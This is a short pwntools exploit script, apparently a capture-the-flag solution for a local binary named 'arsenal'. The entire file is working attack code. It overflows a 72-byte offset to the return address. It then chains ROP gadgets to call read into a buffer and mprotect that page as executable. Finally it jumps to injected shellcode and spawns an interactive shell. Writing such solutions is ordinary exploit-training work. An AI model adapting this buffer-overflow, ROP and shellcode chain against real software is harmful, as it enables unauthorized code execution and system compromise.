#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./arsenal', checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis", "--"]

p = process(elf.path)

OFFSET_TO_RIP = 64+8

#gdb.attach(p)

p.recvuntil(b"pick your weapons:")

shellcode = asm(shellcraft.sh())
shellcode_addr = elf.sym.armory
page = shellcode_addr & ~0xfff
pop_rdi = elf.sym["pop_rdi_ret"]
pop_rsi = elf.sym["pop_rsi_ret"]
pop_rcx = elf.sym["pop_rdx_ret"]
pop_rax = elf.sym["pop_rax_ret"]
syscall = elf.sym["syscall_ret"]
ret_gadget = elf.sym["ret_gadget"]

payload = flat(
    b"A"*OFFSET_TO_RIP,
    p64(pop_rdi), p64(0),
    p64(pop_rsi), p64(shellcode_addr),
    p64(pop_rcx), p64(256),
    p64(pop_rax), p64(0),
    p64(syscall),
    p64(pop_rdi), p64(page),
    p64(pop_rsi), p64(0x1000),
    p64(pop_rcx), p64(7),
    p64(pop_rax), p64(10),
    p64(syscall),
    p64(ret_gadget),    
    p64(shellcode_addr)
)

p.send(payload)

p.send(shellcode.ljust(256, b"\x00"))

p.interactive()
